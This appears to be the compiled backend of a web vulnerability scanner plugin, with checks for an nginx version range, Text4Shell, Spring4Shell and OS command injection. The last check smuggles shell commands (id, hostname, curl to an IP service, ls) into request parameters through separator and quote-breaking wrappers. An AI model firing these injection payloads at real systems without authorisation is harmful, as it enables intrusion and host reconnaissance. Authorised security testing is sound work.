${NGINX2ROOT.cves}

**Preconditions observed remotely:** ${h3Hint ? "HTTP/3 advertised via Alt-Svc (relevant to CVE-2026-121810). " : ""}${h2 ? "HTTP/2 indicated. " : "HTTP/2 negotiation (ALPN h2) should be checked separately. "}The resolver/mirror and mail-proxy flaws depend on server-side config not visible remotely.

**Why this is a candidate, not a confirmation:** distributions backport fixes without changing the version string, and this plugin does **not** send the corruption payloads (the only active trigger crashes nginx \u2014 a destructive DoS).

**Confirm locally:** \`nginx -v\` / \`nginx -V\`; verify against the distro security advisory. **Mitigation:** upgrade to ${NGINX2ROOT.fixed} (or the 1.30.x stable backport \u2265 1.30.7) and restart (reload does not replace the binary); disabling HTTP/2 blocks CVE-2026-123007 and CVE-2026-123633 only.`,
      severity: Severity.MEDIUM,
      validationStatus: "suspected",
      correlation: { requestID: context.target.request.getId(), locations: [] }
    };
    return done({ findings: [finding], state });
  });
  return {
    metadata: {
      id: "nginx2root-detection",
      name: "nginx2root (CVE-2026-123007 cluster)",
      description: "Flags nginx versions within the nginx2root affected range via the Server banner (detection only; no DoS trigger).",
      type: "passive",
      tags: [Tags.RCE, Tags.MEMORY_CORRUPTION, Tags.INFRASTRUCTURE, Tags.OUTDATED_COMPONENT],
      severities: [Severity.MEDIUM],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().build()
  };
});

// packages/backend/src/checks/_definitions/rce-engine.ts
var text4shell = createOobCheck({
  id: "text4shell",
  name: "Text4Shell (CVE-2022-42889)",
  description: "Confirms Commons Text interpolation via a unique OOB lookup (benign; no command executed)",
  tags: [Tags.RCE, Tags.TEMPLATE, Tags.INJECTION],
  severity: Severity.CRITICAL,
  payload: (host) => `\${url:UTF-8:http://${host}/}`,
  oracle: "A unique callback followed a Commons Text ${url:...} interpolation, confirming the vulnerable StringSubstitutor path. Remote code execution is reachable via the ${script:...} lookup, which this check does not exercise."
});
var SPRING_PROBE = "class.module.classLoader.DefaultAssertionStatus=nonsense";
var SPRING_CONTROL = "offensia.control.property.unused=nonsense";
function appendQuery(existing, extra) {
  return existing.length > 0 ? `${existing}&${extra}` : extra;
}
var spring4shell = defineCheck(({ step }) => {
  step("probe", async (state, context) => {
    const request = context.target.request;
    const baselineSpec = request.toSpec();
    const controlSpec = request.toSpec();
    controlSpec.setQuery(appendQuery(controlSpec.getQuery(), SPRING_CONTROL));
    const probeSpec2 = request.toSpec();
    probeSpec2.setQuery(appendQuery(probeSpec2.getQuery(), SPRING_PROBE));
    try {
      const baseline = await context.sdk.requests.send(baselineSpec);
      const control = await context.sdk.requests.send(controlSpec);
      const probe = await context.sdk.requests.send(probeSpec2);
      const baselineCode = baseline.response?.getCode();
      const controlCode = control.response?.getCode();
      const probeCode = probe.response?.getCode();
      if (baselineCode === void 0 || probeCode === void 0) return done({ state });
      const probeRejects = probeCode === 400;
      const baselineOk = baselineCode !== 400;
      const controlOk = controlCode !== 400;
      if (probeRejects && baselineOk && controlOk) {
        const finding = {
          name: "Spring4Shell (CVE-2022-22965) data-binding candidate",
          description: `The crafted Spring data-binding property \`class.module.classLoader.DefaultAssertionStatus\` made the endpoint return **HTTP 400**, while the baseline returned ${baselineCode} and a benign control property returned ${controlCode ?? "n/a"}. This matches the Spring Core class-loader binding reachable in CVE-2022-22965 (Spring MVC/WebFlux on JDK 9+ with a vulnerable Spring, typically on Tomcat).

**Why candidate, not confirmed:** full confirmation requires writing a JSP webshell via \`class.module.classLoader.resources.context.parent.pipeline.first.*\`, which is destructive and **deliberately not performed** by this plugin. Validate in a lab with a benign marker file.

**Fix:** upgrade Spring Framework to 5.3.18 / 5.2.20 or later.`,
          severity: Severity.MEDIUM,
          validationStatus: "suspected",
          correlation: { requestID: probe.request.getId(), locations: [] }
        };
        return done({ findings: [finding], state });
      }
    } catch {
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "spring4shell",
      name: "Spring4Shell (CVE-2022-22965)",
      description: "Benign data-binding differential for Spring Core class-loader injection (no webshell written)",
      type: "active",
      tags: [Tags.RCE, Tags.FRAMEWORK, Tags.INJECTION],
      severities: [Severity.MEDIUM],
      aggressivity: { minRequests: 2, maxRequests: 3 }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ done: false }),
    when: () => true
  };
});
function reconCommand(start, end) {
  return [
    `echo ${start}`,
    `id`,
    `echo HOST=$(hostname 2>/dev/null)`,
    `echo INT_IP=$(hostname -I 2>/dev/null || hostname -i 2>/dev/null)`,
    `echo EXT_IP=$(curl -s --max-time 3 https://api.ipify.org 2>/dev/null || wget -qO- --timeout=3 https://api.ipify.org 2>/dev/null)`,
    `echo CWD=$(pwd 2>/dev/null)`,
    `echo DIRS=$(ls -a 2>/dev/null | head -30 | tr '\\n' ',')`,
    `echo ${end}`
  ].join("; ");
}
var WRAPPERS = [
  (o, c) => `${o}; ${c}`,
  (o, c) => `${o} | ${c}`,
  (o, c) => `${o}
${c}`,
  (o, c) => `${o} && ${c}`,
  (o, c) => `${o}$(${c})`,
  (o, c) => `${o}' ; ${c} ; '`,
  (o, c) => `${o}" ; ${c} ; "`
];
function extractRecon(body, start, end) {
  const startIdx = body.indexOf(start);
  if (startIdx === -1) return void 0;
  const endIdx = body.indexOf(end, startIdx + start.length);
  if (endIdx === -1) return void 0;
  return body.slice(startIdx + start.length, endIdx).trim();
}
var rceRecon = defineCheck(({ step }) => {
  step("build", (state, context) => {
    const targets = extractParameters2(context);
    if (targets.length === 0) return done({ state });
    const nonce = randomHex(4);
    return continueWith({
      nextStep: "probe",
      state: {
        ...state,
        targets,
        targetIndex: 0,
        wrapperIndex: 0,
        startMarker: `o4xR${nonce}START`,
        endMarker: `o4xR${nonce}END`
      }
    });
  });
  step("probe", async (state, context) => {
    if (state.targetIndex >= state.targets.length) return done({ state });
    const param = state.targets[state.targetIndex];
    if (param === void 0) return done({ state });
    if (state.wrapperIndex >= WRAPPERS.length) {
      return continueWith({
        nextStep: "probe",
        state: { ...state, targetIndex: state.targetIndex + 1, wrapperIndex: 0 }
      });
    }
    const wrapper = WRAPPERS[state.wrapperIndex];
    const cmd = reconCommand(state.startMarker, state.endMarker);
    const injected = wrapper(param.value, cmd);
    try {
      const { request, response } = await context.sdk.requests.send(param.inject(injected));
      const body = response?.getBody()?.toText() ?? "";
      const recon = extractRecon(body, state.startMarker, state.endMarker);
      if (recon !== void 0) {
        const finding = {
          name: `OS Command Injection (benign RCE recon) in parameter '${param.name}'`,
          description: `Read-only commands executed on the remote host via parameter \`${param.name}\` and their output was returned in-band. Only reconnaissance commands were run (identity, hostname, internal/external IP, working directory, directory listing) \u2014 no writes, deletes or interactive shell.

**Recovered host context:**
\`\`\`
${recon.slice(0, 2e3)}
\`\`\`

**Impact:** confirmed remote code execution. **Fix:** never pass user input to a shell; use parameterised process APIs with an allow-list.`,
          severity: Severity.CRITICAL,
          validationStatus: "exploitable",
          correlation: { requestID: request.getId(), locations: [] }
        };
        return done({ findings: [finding], state });
      }
    } catch {
    }
    return continueWith({
      nextStep: "probe",
      state: { ...state, wrapperIndex: state.wrapperIndex + 1 }
    });
  });
  return {
    metadata: {
      id: "rce-recon",
      name: "OS Command Injection \u2014 benign host recon",
      description: "On an in-band command-injection point, runs read-only recon (hostname, internal/external IP, directories) to prove execution. No writes.",
      type: "active",
      tags: [Tags.COMMAND_EXECUTION, Tags.RCE, Tags.RECON],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 1, maxRequests: "Infinity" }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ targets: [], targetIndex: 0, wrapperIndex: 0, startMarker: "", endMarker: "" }),
    when: () => true
  };
});

// packages/backend/src/checks/index.ts
var checks = [
  content_discovery_default,
  cookie_httponly_flag_default,
  cookie_secure_flag_default,
  csp_evaluation_default,
  directory_listing_default,
  email_header_injection_default,
  excessive_data_exposure_default,
  form_link_attack_default,
  graphql_field_suggestion_default,
  mixed_content_default,
  secrets_disclosure_default,
  sensitive_data_in_url_default,
  sensitive_discoverer_default,
  serialized_data_marker_default,
  java_deser_watch_default,
  sqli_boolean_blind_default,
  ssiInjection,
  subdomain_takeover_dns_default,
  unauth_api_access_default,
  xpathInjection,
  cachePoisoning,
  cookie_samesite_default,
  crlfInjection,
  htaccess_disclosure_default,
  http_param_pollution_default,
  idorPattern,
  jsonp_callback_default,
  ldapInjection,
  log4shell_default,
  nosqlCheck,
  prototypePollution,
  reflectedXssAdvanced,
  security_headers_missing_default,
  server_version_disclosure_default,
  sqli_mssql_error_default,
  sqli_oracle_error_default,
  sqli_postgres_error_default,
  sqli_sqlite_error_default,
  sstiCheck,
  swagger_exposure_default,
  ssrfOobCheck,
  xxeDetection,
  sqliTimeCheck,
  commandInjectionAdvanced,
  insecureDeserialization,
  pathTraversalAdvanced,
  failOpenCheck,
  richfaces_default,
  httpSmuggling,
  graphqlDepthLimit,
  jwtWeakSigning,
  openRedirectAdvanced,
  hostHeaderAdvanced,
  massAssignment,
  bflaVerbAccess,
  apiRateLimiting,
  fileUploadExtension,
  corsAdvanced,
  clickjackingHeader,
  outdatedServer,
  eolComponents,
  csrfMissing,
  storedXssDetection,
  oauthOidc,
  sessionLifecycle,
  websocketSecurity,
  businessLogic,
  apiInventory,
  webhookSecurity,
  backupFiles,
  debugPanelDiscovery,
  verboseErrorDisclosure,
  sourceMapDisclosure,
  java4shellDetection,
  nginx2rootDetection,
  text4shell,
  spring4shell,
  rceRecon
];

// packages/backend/src/utils/request.ts
function toBasicRequest(request) {
  return {
    id: request.getId(),
    host: request.getHost(),
    port: request.getPort(),
    path: request.getPath(),
    method: request.getMethod()
  };
}

// packages/backend/src/index.ts
async function init(sdk) {
  setSDK(sdk);
  sdk.api.register("getChecks", apiGetChecks);
  sdk.api.register("getUserConfig", apiGetUserConfig);
  sdk.api.register("updateUserConfig", apiUpdateUserConfig);
  sdk.api.register("getQueueTasks", apiGetQueueTasks);
  sdk.api.register("getQueueTask", apiGetQueueTask);
  sdk.api.register("clearQueueTasks", apiClearQueueTasks);
  sdk.api.register("startActiveScan", apiStartActiveScan);
  sdk.api.register("getScanSession", apiGetScanSession);
  sdk.api.register("getScanSessions", apiGetScanSessions);
  sdk.api.register("cancelScanSession", apiCancelScanSession);
  sdk.api.register("pauseScanSession", apiPauseScanSession);
  sdk.api.register("resumeScanSession", apiResumeScanSession);
  sdk.api.register("deleteScanSession", apiDeleteScanSession);
  sdk.api.register("getFindings", apiGetFindings);
  sdk.api.register("getCoverage", apiGetCoverage);
  sdk.api.register("clearFindings", apiClearFindings);
  const checksStore = ChecksStore.get();
  checksStore.register(...checks);
  const configStore = ConfigStore.get();
  const scannerStore = ScannerStore.get();
  const queueStore = QueueStore.get();
  await configStore.initialize(sdk);
  await scannerStore.initialize(sdk);
  const project = await sdk.projects.getCurrent();
  let currentProjectId = project?.getId();
  queueStore.switchProject(currentProjectId);
  CoverageStore.get().switchProject(currentProjectId);
  let passiveDedupeKeys = /* @__PURE__ */ new Map();
  HistoryHighlightStore.get().switchProject();
  sdk.events.onInterceptResponse((sdk2, request) => {
    const runProjectGeneration = projectGeneration;
    void (async () => {
    const config = configStore.getUserConfig();
    if (!config.passive.enabled) return;
    const scopeIDs = config.passive.scopeIDs.length > 0 ? config.passive.scopeIDs : (await sdk2.scope.getAll()).map((scope) => scope.id);
    if (runProjectGeneration !== projectGeneration || scopeIDs.length === 0 || !sdk2.requests.inScope(request, scopeIDs)) return;
    const passiveChecks = checksStore.select({
      type: "passive",
      overrides: config.passive.overrides
    });
    if (passiveChecks.length === 0) return;
    const passiveTaskID = createPrefixedRandomId("pscan-");
    queueStore.addTask(passiveTaskID, toBasicRequest(request));
    void (async () => {
      const registry = createRegistry();
      for (const check of passiveChecks) {
        registry.register(check);
      }
      const runnable = registry.create(sdk2, {
        aggressivity: config.passive.aggressivity,
        scopeIDs,
        concurrentChecks: 2,
        concurrentRequests: config.passive.concurrentRequests,
        concurrentTargets: 1,
        severities: config.passive.severities,
        scanTimeout: 5 * 60,
        checkTimeout: 2 * 60,
        requestTimeout: config.requestTimeout ?? 120,
        requestsDelayMs: 0
      });
      runnable.externalDedupeKeys(passiveDedupeKeys);
      try {
        queueStore.addActiveRunnable(passiveTaskID, runnable);
        queueStore.updateTaskStatus(passiveTaskID, "running");
        runnable.on("scan:check-started", ({ checkID }) => {
          queueStore.addExecutedCheck(passiveTaskID, checkID);
        });
        runnable.on("scan:check-finished", ({ checkID, targetRequestID }) => {
          const completion = checksStore.getMetadata().find((check) => check.id === checkID)?.completionCoverage;
          CoverageStore.get().recordCompletion(checkID, targetRequestID, completion);
        });
        runnable.on("scan:finding", async ({ finding, checkID }) => {
          CoverageStore.get().recordFinding(checkID, request.getId(), finding.validationStatus);
          const reqResp = await sdk2.requests.get(finding.correlation.requestID);
          if (!reqResp) return;
          if (!config.passive.severities.includes(finding.severity)) return;
          const stored = {
            id: createPrefixedRandomId("find-"),
            name: finding.name,
            description: finding.description,
            severity: finding.severity,
            validationStatus: validationStatusFor(finding),
            checkID,
            sessionID: passiveTaskID,
            requestID: finding.correlation.requestID,
            historyRequestID: request.getId(),
            host: reqResp.request.getHost(),
            path: reqResp.request.getPath(),
            detectedAt: Date.now()
          };
          const isNew = FindingsStore.get().add(stored);
          if (!isNew) return;
          const wrappedDescription = `Severity: \`${finding.severity.toUpperCase()}\`. Validation: \`${stored.validationStatus}\`. Check: \`${checkID}\`.

${finding.description}`;
          sdk2.findings.create({
            reporter: "OffensIA Scanner: Passive",
            request: reqResp.request,
            title: finding.name,
            description: wrappedDescription
          });
        });
        const result4 = await runnable.run([request.getId()]);
        switch (result4.kind) {
          case "Finished":
            queueStore.updateTaskStatus(passiveTaskID, "completed");
            break;
          case "Interrupted":
            queueStore.updateTaskStatus(passiveTaskID, "cancelled", result4.reason);
            break;
          case "Error":
            queueStore.updateTaskStatus(passiveTaskID, "failed", result4.error);
            break;
        }
      } catch (error) {
        queueStore.updateTaskStatus(
          passiveTaskID,
          "failed",
          error instanceof Error ? error.message : "Unknown error"
        );
      } finally {
        queueStore.removeActiveRunnable(passiveTaskID);
      }
    })();
    })().catch((error) => sdk2.console?.error?.(`OffensIA passive scan setup failed: ${error}`));
  });
  sdk.events.onProjectChange(async (sdk2, project2) => {
    const projectId = project2?.getId();
    if (projectId === currentProjectId) return;
    currentProjectId = projectId;
    queueStore.clearTasks();
    passiveDedupeKeys = /* @__PURE__ */ new Map();
    const runningSessionIds = scannerStore.listRunningSessionIds();
    for (const sessionId of runningSessionIds) {
      const runnable = scannerStore.getRunnable(sessionId);
      scannerStore.interruptSession(sessionId, "ProjectChanged", "");
      void runnable?.cancel("ProjectChanged");
    }
    await configStore.switchProject(projectId);
    await scannerStore.switchProject(projectId);
    queueStore.switchProject(projectId);
  });
}
export {
  init
};
